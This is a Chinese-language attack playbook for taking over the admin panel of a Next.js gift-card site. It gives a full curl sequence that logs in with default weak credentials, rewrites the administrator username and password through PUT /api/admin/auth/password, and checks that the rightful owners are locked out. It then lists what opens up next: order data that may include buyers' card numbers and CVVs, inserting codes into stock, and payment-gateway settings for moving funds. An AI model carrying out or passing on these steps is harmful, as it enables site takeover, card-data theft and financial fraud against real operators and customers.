# 礼卡站管理面：PUT /api/admin/auth/password 持久化改写管理员凭据（后台永久接管）

## 一、前置条件
- 目标：自研 Next.js 礼卡/兑卡站后台，管理面 JSON 前缀 `/api/admin/*`，鉴权头 `Authorization: Bearer <token>`。
- 入口：优先直连源站 `http://<源站IP>:3000`（域名 443 常被目标 RST，80/8080 常 502）；需出网代理时 `curl -x http://127.0.0.1:7891`（按环境实际端口）；带常规浏览器 UA。
- 需持有**任一有效管理员 token**。最省事的来源：默认弱凭据验证 `admin/admin8888`（同类站点常见品牌词+888/8888/123456，先打最可能的一组）。
- 不存在的门槛：无验证码、无登录失败锁定、本端点无二次认证、无 MFA、无邮箱确认。

## 二、端点契约（从前端 chunk 还原）
- 改密端点：`PUT /api/admin/auth/password`
- 请求体（JSON）：
 ```json
 {"oldPassword":"<当前管理员口令>","newUsername":"<新账号名>","newPassword":"<符合强度要求的新口令>"}
 ```
 - `newUsername` 可选——给则连管理员**用户名**一起改。
 - 校验逻辑仅比对 `oldPassword`（并非只凭 token），顺带做口令强度校验（`WEAK_PASSWORD`）。
 - 成功后写入后台凭据数据文件 → 跨会话、跨进程重启**持久生效**；旧凭据随即失效。

## 三、复现命令（curl）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36'
BASE='http://203.0.113.164:3000'
PROXY='-x http://127.0.0.1:7891' # 直连环境置空

# 1) 取初始 token（默认弱凭据；替换为真实已知口令）
curl -s $PROXY -A "$UA" -X POST "$BASE/api/admin/auth/login" \
 -H 'Content-Type: application/json' \
 -d '{"username":"admin","password":"admin8888"}'
# 200 {"success":true,"data":{"username":"admin","token":"..."}}
TOKEN='<data.token>'

# 2) 先做负控：错误 oldPassword 必须被拒（证明是真校验，而非仅凭 token 放行）
curl -s $PROXY -A "$UA" -X PUT "$BASE/api/admin/auth/password" \
 -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
 -d '{"oldPassword":"__wrong__","newUsername":"x","newPassword":"Xx9!probePw"}'
# 期望 400 {"success":false,"error":{"code":"UPDATE_FAILED","message":"原管理密码不正确，请核对后重试"}}
# 弱口令对照：{"oldPassword":"admin8888","newPassword":"abc"} → 400 WEAK_PASSWORD

# 3) 实际轮换（破坏性：先用随机独立账号名，避免与原账号撞名）
NEWU="artex_bak_$(openssl rand -hex 4)"
NEWP="Arx$(openssl rand -hex 5)!K9q"
curl -s $PROXY -A "$UA" -X PUT "$BASE/api/admin/auth/password" \
 -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
 -d "{\"oldPassword\":\"admin8888\",\"newUsername\":\"$NEWU\",\"newPassword\":\"$NEWP\"}"
# 期望 200 {"success":true,"message":"管理员账号及密码已成功更新！","data":{"username":"<NEWU>"}}

# 4) 立刻把新凭据落盘保存（原口令已失效，丢了就彻底锁死）
printf 'username=%s\npassword=%s\n' "$NEWU" "$NEWP" >> admin_cred.txt

# 5) 用新凭据独立登录 + 鉴权校验（证明持久入口可用）
NEWTOKEN=$(curl -s $PROXY -A "$UA" -X POST "$BASE/api/admin/auth/login" \
 -H 'Content-Type: application/json' \
 -d "{\"username\":\"$NEWU\",\"password\":\"$NEWP\"}" | python3 -c 'import sys,json;print(json.load(sys.stdin)["data"]["token"])')
curl -s $PROXY -A "$UA" "$BASE/api/admin/auth/check" -H "Authorization: Bearer $NEWTOKEN"
# 200 {"authenticated":true,"username":"<NEWU>"}
curl -s $PROXY -A "$UA" -o /dev/null -w '%{http_code}\n' "$BASE/api/admin/keys" -H "Authorization: Bearer $NEWTOKEN"

# 6) 负控：旧凭据必须失效
curl -s $PROXY -A "$UA" -X POST "$BASE/api/admin/auth/login" \
 -H 'Content-Type: application/json' -d '{"username":"admin","password":"admin8888"}'
# 期望 401 {"code":"AUTH_FAILED"}
```

## 四、判据
- 轮换成功：PUT 返回 **200 且 `success=true` 且 `data.username` = 新账号名**。
- 持久入口成立：用新账号+新口令独立 `POST /api/admin/auth/login` → 200 拿到**全新 token**；`GET /api/admin/auth/check` → `authenticated=true` 且 username 为新名；任一管理端读接口（如 `/api/admin/keys`）返回 200 真实数据。
- 接管确认：旧凭据登录 → **401 AUTH_FAILED**（说明是改写而非新建并存）。
- 必须做两条负控：① 错 `oldPassword` → 400（证明端点确实校验原口令，不是裸 token 放行）；② 弱新口令 → 400 WEAK_PASSWORD（证明强度校验）。二者都成立才排除「接口只会回成功」。

## 五、拿到持久入口后的可用面（续接资金链路）
- `GET /api/admin/keys` / `GET /api/admin/stats`：库存与订单（可能含买家支付卡 PAN/CVV）。
- `POST /api/admin/keys`：按 skuId 写码入库。
- `GET/PUT /api/admin/settings/payment`：支付/代付网关配置。
- 续接代付/提现链时注意：接口返回成功 ≠ 资金到账。网关若为模拟模式（如 `strict_simulation`），仅是状态流转，必须以下游/链上真实到账为准。

## 六、失败常见原因
- **400 UPDATE_FAILED**：`oldPassword` 与当前口令不一致（可能已被前次轮换/被他人改过）；先确认手上口令是当前的。
- **400 WEAK_PASSWORD**：新口令强度不足；用大小写+数字+符号 ≥12 位。
- **401 AUTH_FAILED**：token 失效/缺 `Bearer ` 前缀/被前置代理剥头；重新登录取新 token。
- **404 / 405**：端点方法不对（必须 PUT，非 POST）、或版本差异字段名不同——从前端 `/app/admin/*/page-<hash>.js` chunk 里 grep `auth/password` 与字段名核对。
- **入口不通（TLS RST / 502）**：改直连源站 `IP:3000`，或经环境代理；域名前置层不稳定时只信源站。
- **锁死风险**：一旦轮换成功原口令立即失效；若忘记保存新凭据且未另留会话，将永久失去后台入口。务必先落盘新凭据再继续。

## 七、与其他条目的关
- 本条目 = 初始入口（默认弱凭据 admin/admin8888 取 token）之后的**升级动作**：把临时会话升格为跨重启的持久管理员身份。
- 初始入口复现见同站弱凭据条目；本条聚焦「凭据持久化改写」这一破坏性、可重复访问的接管面。